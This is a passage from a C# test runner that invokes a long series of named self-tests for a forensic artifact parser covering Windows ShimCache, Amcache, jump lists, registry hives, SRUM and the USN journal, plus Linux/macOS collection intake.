            failed += RunOne("ShimCache_offline_old_placeholder", () => CheckOfflineShim("old_placeholder"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_cleanup", () => CheckOfflineShim("old_cleanup"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_sparse", () => CheckOfflineShim("sparse"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_short_dword", () => CheckOfflineShim("short_dword"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_long_dword", () => CheckOfflineShim("long_dword"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_finish", () => CheckOfflineShim("finish"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_junction", () => CheckOfflineShim("junction"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_single", () => CheckOfflineShim("old_single"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_warning", () => CheckOfflineShim("old_warning"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_start_failure", () => CheckOfflineShim("start_failure"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_pressure", () => CheckOfflineShim("pressure"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_timeout", () => CheckOfflineShim("timeout"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_rows_warning", () => CheckOfflineShim("old_rows_warning"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_refused_log", () => CheckOfflineShim("old_refused_log"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_after_start", () => CheckOfflineShim("old_after_start"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_missing_warning", () => CheckOfflineShim("old_missing_warning"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_checksum", () => CheckOfflineShim("checksum"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_copy_failure", () => CheckOfflineShim("copy_failure"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_stopped", () => CheckOfflineShim("stopped"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_current2", () => CheckOfflineShim("current2"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_missing_select", () => CheckOfflineShim("missing_select"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_missing_key", () => CheckOfflineShim("missing_key"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_missing_value", () => CheckOfflineShim("missing_value"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_empty", () => CheckOfflineShim("empty"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_big_data", () => CheckOfflineShim("big_data"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_garbage", () => CheckOfflineShim("garbage"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_dirty", () => CheckOfflineShim("dirty"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_replay", () => CheckOfflineShim("replay"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_oversize", () => CheckOfflineShim("oversize"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_reader_throws", () => CheckOfflineShim("throws"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_legacy_layouts_and_bounds", ShimCache_legacy_layouts_and_bounds, sb) ? 0 : 1;
            failed += RunOne("ShimCache_structured_win10_entry_recovers_path_and_filetime", ShimCache_structured_win10_entry_recovers_path_and_filetime, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_ingests_artifacts_and_builds_summary", AnalyzeFolder_ingests_artifacts_and_builds_summary, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_readonly_workspace_rejects_forged_canonical_and_stabilizes_digest", AnalyzeFolder_readonly_workspace_rejects_forged_canonical_and_stabilizes_digest, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_source_change_is_rejected_before_fact_build", AnalyzeFolder_source_change_is_rejected_before_fact_build, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_missing_source_is_rejected_before_fact_build", AnalyzeFolder_missing_source_is_rejected_before_fact_build, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_preexisting_fact_store_is_not_trusted", AnalyzeFolder_preexisting_fact_store_is_not_trusted, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_preexisting_fact_store_is_not_trusted", AnalyzeFolder_uac_preexisting_fact_store_is_not_trusted, sb) ? 0 : 1;
            failed += RunOne("AnalyzeArchive_preexisting_fact_store_is_not_trusted", AnalyzeArchive_preexisting_fact_store_is_not_trusted, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_process_snapshot_derives_canonical_process_csv", AnalyzeFolder_uac_process_snapshot_derives_canonical_process_csv, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_bodyfile_derives_activity_timeline", AnalyzeFolder_uac_bodyfile_derives_activity_timeline, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_auth_log_derives_structured_auth_facts", AnalyzeFolder_uac_auth_log_derives_structured_auth_facts, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_network_snapshot_derives_network_connection_facts", AnalyzeFolder_uac_network_snapshot_derives_network_connection_facts, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_persistence_derives_linux_macos_facts", AnalyzeFolder_uac_persistence_derives_linux_macos_facts, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_journal_derives_header_and_boot_facts", AnalyzeFolder_uac_journal_derives_header_and_boot_facts, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_native_journal_parses_events_and_auth", AnalyzeFolder_uac_native_journal_parses_events_and_auth, sb) ? 0 : 1;
            failed += RunOne("UacJournalReader_synthetic_edge_cases", UacJournalReader_synthetic_edge_cases, sb) ? 0 : 1;
            failed += JournalSelfTests.RunAll(sb);
            failed += RunOne("Amcache_offline_modern", () => CheckOfflineAmcache("modern"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_legacy", () => CheckOfflineAmcache("legacy"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_absent", () => CheckOfflineAmcache("absent"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_corrupt", () => CheckOfflineAmcache("corrupt"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_garbage", () => CheckOfflineAmcache("garbage"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_replay", () => CheckOfflineAmcache("replay"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_recovery", () => CheckOfflineAmcache("recovery"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_junction", () => CheckOfflineAmcache("junction"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_idx", () => CheckOfflineAmcache("idx"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_cap", () => CheckOfflineAmcache("cap"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_depth", () => CheckOfflineAmcache("depth"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_path", () => CheckOfflineAmcache("path"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_names", () => CheckOfflineAmcache("names"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_hex", () => CheckOfflineAmcache("hex"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_siblings", () => CheckOfflineAmcache("siblings"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_skipped", () => CheckOfflineAmcache("skipped"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_queryfail", () => CheckOfflineAmcache("queryfail"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_emptyquery", () => CheckOfflineAmcache("emptyquery"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_parity", () => CheckOfflineAmcache("parity"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_regcount", () => CheckOfflineAmcache("regcount"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_regsize", () => CheckOfflineAmcache("regsize"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_regtotal", () => CheckOfflineAmcache("regtotal"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_readerfail", () => CheckOfflineAmcache("readerfail"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_readerempty", () => CheckOfflineAmcache("readerempty"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_limitthrow", () => CheckOfflineAmcache("limitthrow"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_unsupported", () => CheckOfflineAmcache("unsupported"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_work", () => CheckOfflineAmcache("work"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_badchild", () => CheckOfflineAmcache("badchild"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_badvalue", () => CheckOfflineAmcache("badvalue"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_samebranch", () => CheckOfflineAmcache("samebranch"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_slashchild", () => CheckOfflineAmcache("slashchild"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_nulchild", () => CheckOfflineAmcache("nulchild"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_emptychild", () => CheckOfflineAmcache("emptychild"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_dupvalue", () => CheckOfflineAmcache("dupvalue"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_dupchild", () => CheckOfflineAmcache("dupchild"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_mountthrow", () => CheckOfflineAmcache("mountthrow"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_failurecap", () => CheckOfflineAmcache("failurecap"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_badsibling", () => CheckOfflineAmcache("badsibling"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_programthrow", () => CheckOfflineAmcache("programthrow"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_offdup", () => CheckOfflineAmcache("offdup"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_duplicate", () => CheckOfflineAmcache("duplicate"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_bigdata", () => CheckOfflineAmcache("bigdata"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_manyvalues", () => CheckOfflineAmcache("manyvalues"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_manykeys", () => CheckOfflineAmcache("manykeys"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_totaldata", () => CheckOfflineAmcache("totaldata"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_longnames", () => CheckOfflineAmcache("longnames"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_link", () => CheckOfflineAmcache("link"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_overflow", () => CheckOfflineAmcache("overflow"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_missing", () => CheckOfflineAmcache("missing"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_partial", () => CheckOfflineAmcache("partial"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_types", () => CheckOfflineAmcache("types"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_cleanup", () => CheckOfflineAmcache("cleanup"), sb) ? 0 : 1;
            failed += RunOne("Amcache_offline_dirtycap", () => CheckOfflineAmcache("dirtycap"), sb) ? 0 : 1;
            failed += RunOne("Amcache_copy_failures", AmcacheCopyFailures, sb) ? 0 : 1;
            failed += RunOne("Amcache_legacy_numbered", AmcacheLegacyNumbered, sb) ? 0 : 1;
            failed += RunOne("Amcache_modern_ignores_numbered", AmcacheModernIgnoresNumbered, sb) ? 0 : 1;
            failed += RunOne("Amcache_legacy_partial_keys", AmcacheLegacyPartialKeys, sb) ? 0 : 1;
            failed += RunOne("Amcache_legacy_fallbacks", AmcacheLegacyFallbacks, sb) ? 0 : 1;
            failed += RunOne("Amcache_legacy_bad_install_date", AmcacheLegacyBadInstallDate, sb) ? 0 : 1;
            failed += RunOne("Amcache_legacy_mounted_lastwrite", AmcacheLegacyMountedLastWrite, sb) ? 0 : 1;
            failed += RunOne("RawNtfs_synthetic", RawNtfsSelfTests.Run, sb) ? 0 : 1;
            failed += RunOne("TreeJumpLists", TreeJumpLists, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_paths", TreeLnkIdList_paths, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_malformed", TreeLnkIdList_malformed, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_jump_lists_and_facts", TreeLnkIdList_jump_lists_and_facts, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_spoofed_names", TreeLnkIdList_spoofed_names, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_damaged_lists_leave_notes", TreeLnkIdList_damaged_lists_leave_notes, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_shellbags_decoder_changes", TreeLnkIdList_shellbags_decoder_changes, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_uri_must_be_clean", TreeLnkIdList_uri_must_be_clean, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_zip_and_view_names", TreeLnkIdList_zip_and_view_names, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_server_root", TreeLnkIdList_server_root, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_shellbags_zip_and_server", TreeLnkIdList_shellbags_zip_and_server, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_final_validator_routes", TreeLnkIdList_final_validator_routes, sb) ? 0 : 1;
            failed += RunOne("TreeLnkIdList_final_validator_strings", TreeLnkIdList_final_validator_strings, sb) ? 0 : 1;
            failed += RunOne("JumpDiagnostics", JumpDiagnostics, sb) ? 0 : 1;
            failed += RunOne("JumpAdjacent", JumpAdjacent, sb) ? 0 : 1;
            failed += RunOne("JumpEmpty", JumpEmpty, sb) ? 0 : 1;
            failed += RunOne("JumpRejectedStream", JumpRejectedStream, sb) ? 0 : 1;
            failed += RunOne("JumpDenseRepeated", JumpDenseRepeated, sb) ? 0 : 1;
            failed += RunOne("JumpDenseDistinct", JumpDenseDistinct, sb) ? 0 : 1;
            failed += RunOne("JumpDenseUninterrupted", JumpDenseUninterrupted, sb) ? 0 : 1;
            failed += RunOne("JumpFallbackLimit", JumpFallbackLimit, sb) ? 0 : 1;
            failed += RunOne("JumpFallbackLimitBoundary", JumpFallbackLimitBoundary, sb) ? 0 : 1;
            failed += RunOne("JumpFallbackFacts", JumpFallbackFacts, sb) ? 0 : 1;
            failed += RunOne("JumpCustomContainer", JumpCustomContainer, sb) ? 0 : 1;
            failed += RunOne("JumpVolumes", JumpVolumes, sb) ? 0 : 1;
            failed += RunOne("JumpLinkIds", JumpLinkIds, sb) ? 0 : 1;
            failed += RunOne("JumpInvalidTime", JumpInvalidTime, sb) ? 0 : 1;
            failed += RunOne("JumpRecordLimit", JumpRecordLimit, sb) ? 0 : 1;
            failed += RunOne("JumpSurrogate", JumpSurrogate, sb) ? 0 : 1;
            failed += RunOne("JumpPropertyStore", JumpPropertyStore, sb) ? 0 : 1;
            failed += RunOne("JumpUnpaddedLastSector", JumpUnpaddedLastSector, sb) ? 0 : 1;
            failed += RunOne("JumpPartialDirectorySector", JumpPartialDirectorySector, sb) ? 0 : 1;
            failed += RunOne("JumpPropertyStoreEdges", JumpPropertyStoreEdges, sb) ? 0 : 1;
            failed += RunOne("JumpPartialMiniFatSector", JumpPartialMiniFatSector, sb) ? 0 : 1;
            failed += RunOne("JumpTreeIntake", JumpTreeIntake, sb) ? 0 : 1;
            failed += RunOne("JumpFileTimes", JumpFileTimes, sb) ? 0 : 1;
            failed += RunOne("TreeTask_EncodingsAndMetadata", TreeTask_EncodingsAndMetadata, sb) ? 0 : 1;
            failed += RunOne("TreeTask_ActionsAndComHandler", TreeTask_ActionsAndComHandler, sb) ? 0 : 1;
            failed += RunOne("TreeTask_UntrustedXmlAndSkips", TreeTask_UntrustedXmlAndSkips, sb) ? 0 : 1;
            failed += RunOne("TreeTask_CaseLimits", TreeTask_CaseLimits, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LiveOutputPinned", TreeTask_LiveOutputPinned, sb) ? 0 : 1;
            failed += RunOne("TreeTask_IntakeVolumeRulesAndCaps", TreeTask_IntakeVolumeRulesAndCaps, sb) ? 0 : 1;
            failed += RunOne("TreeTask_ZipFolderAndGuidedHunt", TreeTask_ZipFolderAndGuidedHunt, sb) ? 0 : 1;
            failed += RunOne("TreeTask_VelociraptorEscapedUriMismatch", TreeTask_VelociraptorEscapedUriMismatch, sb) ? 0 : 1;
            failed += RunOne("TreeTask_DeepNestingAndNonRecursiveText", TreeTask_DeepNestingAndNonRecursiveText, sb) ? 0 : 1;
            failed += RunOne("TreeTask_IntakePrecedence", TreeTask_IntakePrecedence, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LiveSafetyLimitsAndWarnings", TreeTask_LiveSafetyLimitsAndWarnings, sb) ? 0 : 1;
            failed += RunOne("TreeTask_StrictEncoding", TreeTask_StrictEncoding, sb) ? 0 : 1;
            failed += RunOne("TreeTask_VelociraptorMftTime", TreeTask_VelociraptorMftTime, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LiveCompatWithMain", TreeTask_LiveCompatWithMain, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LargeUriStringReuse", TreeTask_LargeUriStringReuse, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LiveTextBudget", TreeTask_LiveTextBudget, sb) ? 0 : 1;
            failed += RunOne("TreeTask_DuplicateElements", TreeTask_DuplicateElements, sb) ? 0 : 1;
            failed += RunOne("TreeTask_LongNamespaceIsLinear", TreeTask_LongNamespaceIsLinear, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_ReaderFeatures", TreeRegistry_ReaderFeatures, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_MalformedHives", TreeRegistry_MalformedHives, sb) ? 0 : 1;
            failed += RunOne("TreeSam_Accounts", TreeSam_Accounts, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_AutorunsAndGuidedHunt", TreeRegistry_AutorunsAndGuidedHunt, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_ServicesAndGuidedHunt", TreeRegistry_ServicesAndGuidedHunt, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_DirtyHiveAndMissingKeys", TreeRegistry_DirtyHiveAndMissingKeys, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_IntakeRulesAndCaps", TreeRegistry_IntakeRulesAndCaps, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_LiveCompat", TreeRegistry_LiveCompat, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_AttacksAndWorkBudget", TreeRegistry_R2_AttacksAndWorkBudget, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_CellBoundariesAndCorruption", TreeRegistry_R2_CellBoundariesAndCorruption, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_PerHiveExceptionIsolation", TreeRegistry_R2_PerHiveExceptionIsolation, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_BudgetsOrderAndCuts", TreeRegistry_R2_BudgetsOrderAndCuts, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_UnquotedServiceAndSecProduct", TreeRegistry_R2_UnquotedServiceAndSecProduct, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R2_CacheWarningsDecodeAndArtifacts", TreeRegistry_R2_CacheWarningsDecodeAndArtifacts, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R3_BigDataAndSortDedup", TreeRegistry_R3_BigDataAndSortDedup, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R3_CacheClassificationsAndBudgets", TreeRegistry_R3_CacheClassificationsAndBudgets, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R3_StreamingHintsDedupAndPaths", TreeRegistry_R3_StreamingHintsDedupAndPaths, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R4_CacheRecoveryAndBaseBlockStatus", TreeRegistry_R4_CacheRecoveryAndBaseBlockStatus, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R4_MultiSzPathsDiagCapAndStaleWarnings", TreeRegistry_R4_MultiSzPathsDiagCapAndStaleWarnings, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R5_Marvin32AndReplayCore", TreeRegistry_R5_Marvin32AndReplayCore, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R5_GrowthGapsHashesAndOldLogs", TreeRegistry_R5_GrowthGapsHashesAndOldLogs, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R5_LogSafetyLimitsAndCache", TreeRegistry_R5_LogSafetyLimitsAndCache, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R6_LogValidationAndSequencing", TreeRegistry_R6_LogValidationAndSequencing, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R6_GrowthBudgetAndPartialWording", TreeRegistry_R6_GrowthBudgetAndPartialWording, sb) ? 0 : 1;
            failed += RunOne("TreeRegistry_R6_CacheFingerprintAndEnumerator", TreeRegistry_R6_CacheFingerprintAndEnumerator, sb) ? 0 : 1;
            failed += RunOne("TreeUsbDevice_Win10Win7AndSerialUnique", TreeUsbDevice_Win10Win7AndSerialUnique, sb) ? 0 : 1;
            failed += RunOne("TreeUsbDevice_EmdMgmtAndWpdOnly", TreeUsbDevice_EmdMgmtAndWpdOnly, sb) ? 0 : 1;
            failed += RunOne("TreeUsbDevice_HostileInputsCapsAndRevision", TreeUsbDevice_HostileInputsCapsAndRevision, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_UsbInstallsAndPacificTime", TreeSetupApi_UsbInstallsAndPacificTime, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_TimeZoneRules", TreeSetupApi_TimeZoneRules, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_EncodingsAndHostileInput", TreeSetupApi_EncodingsAndHostileInput, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_CapsAndIntake", TreeSetupApi_CapsAndIntake, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_TimeFieldsAndBiasLimits", TreeSetupApi_TimeFieldsAndBiasLimits, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_ReaderHardening", TreeSetupApi_ReaderHardening, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_EarliestAndIdentity", TreeSetupApi_EarliestAndIdentity, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_ConvertibleFirstAndTokens", TreeSetupApi_ConvertibleFirstAndTokens, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_SkippedLogsInCacheIdentity", TreeSetupApi_SkippedLogsInCacheIdentity, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_HiveReadFailure", TreeSetupApi_HiveReadFailure, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_EarliestWarningWording", TreeSetupApi_EarliestWarningWording, sb) ? 0 : 1;
            failed += RunOne("TreeSetupApi_ControlSetAndLongNames", TreeSetupApi_ControlSetAndLongNames, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_UsrClassIntakeRulesAndCaps", TreeUserActivity_UsrClassIntakeRulesAndCaps, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_UserAssistFormatsAndLimits", TreeUserActivity_UserAssistFormatsAndLimits, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_ShellItemDecoderTypesAndVersions", TreeUserActivity_ShellItemDecoderTypesAndVersions, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_ShellItemMalformedNeverThrows", TreeUserActivity_ShellItemMalformedNeverThrows, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_ShellItemCdBurnAndNames", TreeUserActivity_ShellItemCdBurnAndNames, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_BagMruWalkAndLimits", TreeUserActivity_BagMruWalkAndLimits, sb) ? 0 : 1;
            failed += RunOne("TreeShellBags_strict_fs_segments", TreeShellBags_strict_fs_segments, sb) ? 0 : 1;
            failed += RunOne("TreeShellBags_strict_unc_roots", TreeShellBags_strict_unc_roots, sb) ? 0 : 1;
            failed += RunOne("TreeShellBags_live_decoded_path_rules", TreeShellBags_live_decoded_path_rules, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_OneOpenReplayAndCache", TreeUserActivity_OneOpenReplayAndCache, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R2_ShellItemReviewAndNewLayouts", TreeUserActivity_R2_ShellItemReviewAndNewLayouts, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R2_UserAssistGuid1980AndSanitize", TreeUserActivity_R2_UserAssistGuid1980AndSanitize, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R2_BagTimeMruPathsZipAndSecurity", TreeUserActivity_R2_BagTimeMruPathsZipAndSecurity, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R3_TruncationAndTermination", TreeUserActivity_R3_TruncationAndTermination, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R4_LosslessNames", TreeUserActivity_R4_LosslessNames, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R4_SharedLfHintBucket", TreeUserActivity_R4_SharedLfHintBucket, sb) ? 0 : 1;
            failed += RunOne("TreeUserActivity_R3_TotalPathLengthPropertyViewAndDuplicateMru", TreeUserActivity_R3_TotalPathLengthPropertyViewAndDuplicateMru, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_SparseV2V3V4AndPagePadding", TreeUsn_SparseV2V3V4AndPagePadding, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_CorruptHeadersResyncAndOutOfRangeTime", TreeUsn_CorruptHeadersResyncAndOutOfRangeTime, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_RingBufferTailWindowAndBudget", TreeUsn_RingBufferTailWindowAndBudget, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_OlderKeys", TreeUsn_OlderKeys, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_MftPathResolutionAndErrors", TreeUsn_MftPathResolutionAndErrors, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_IntakeLayoutsAndOtherVolumeWarning", TreeUsn_IntakeLayoutsAndOtherVolumeWarning, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_ForbiddenNameChars", TreeUsn_R2_ForbiddenNameChars, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_DriveFromEvidenceRootName", TreeUsn_R2_DriveFromEvidenceRootName, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_CacheInvalidationRevision15AndLiveCompat", TreeUsn_CacheInvalidationRevision15AndLiveCompat, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_LiveMftUnchangedAndStrictFileNameValidation", TreeUsn_R2_LiveMftUnchangedAndStrictFileNameValidation, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_FixupAndRecordSizeValidation", TreeUsn_R2_FixupAndRecordSizeValidation, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_DepthCacheHitAndExtensionSequence", TreeUsn_R2_DepthCacheHitAndExtensionSequence, sb) ? 0 : 1;
            failed += RunOne("TreeUsn_R2_BudgetsUnknownDriveZeroScanAndNames", TreeUsn_R2_BudgetsUnknownDriveZeroScanAndNames, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_DirtyDetectionByTypeOnly", TreeSrum_DirtyDetectionByTypeOnly, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_FileSelectionBoundsReparseAndBaseName", TreeSrum_FileSelectionBoundsReparseAndBaseName, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_CommandLineSuccessFailureTimeoutAndCleanup", TreeSrum_CommandLineSuccessFailureTimeoutAndCleanup, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_CacheFingerprintRevision14AndOversizeSkip", TreeSrum_CacheFingerprintRevision14AndOversizeSkip, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R2_IsolationJunctionAclAndCleanupIdentity", TreeSrum_R2_IsolationJunctionAclAndCleanupIdentity, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R2_HardLinkRejectedAndMetadataOverload", TreeSrum_R2_HardLinkRejectedAndMetadataOverload, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R2_JobTimeoutNonStoppableGrowthCapAndFreeSpace", TreeSrum_R2_JobTimeoutNonStoppableGrowthCapAndFreeSpace, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R2_FingerprintUnifiedSelectionForeignChkIncompleteAndNoHash", TreeSrum_R2_FingerprintUnifiedSelectionForeignChkIncompleteAndNoHash, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R3_HeldHandleBlocksRenameAndIdentityRechecks", TreeSrum_R3_HeldHandleBlocksRenameAndIdentityRechecks, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R3_PostExitGrowthMeasurementFailureAndFreeSpace", TreeSrum_R3_PostExitGrowthMeasurementFailureAndFreeSpace, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R3_DaclReadbackHardLinkCleanupRetriesAndJobInherit", TreeSrum_R3_DaclReadbackHardLinkCleanupRetriesAndJobInherit, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R4_AtomicCreateCollisionAndUntrustedCleanup", TreeSrum_R4_AtomicCreateCollisionAndUntrustedCleanup, sb) ? 0 : 1;
